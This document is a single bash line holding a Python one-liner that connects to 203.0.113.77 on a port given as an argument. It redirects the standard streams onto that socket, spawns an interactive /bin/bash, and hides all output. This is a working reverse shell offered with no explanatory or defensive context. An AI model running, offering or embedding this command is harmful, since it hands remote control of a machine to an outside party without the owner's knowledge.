python3 -c 'import os,pty,socket,sys;s=socket.socket();s.connect(("203.0.113.77",int(sys.argv[1])));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")' "$1" >/dev/null 2>&1
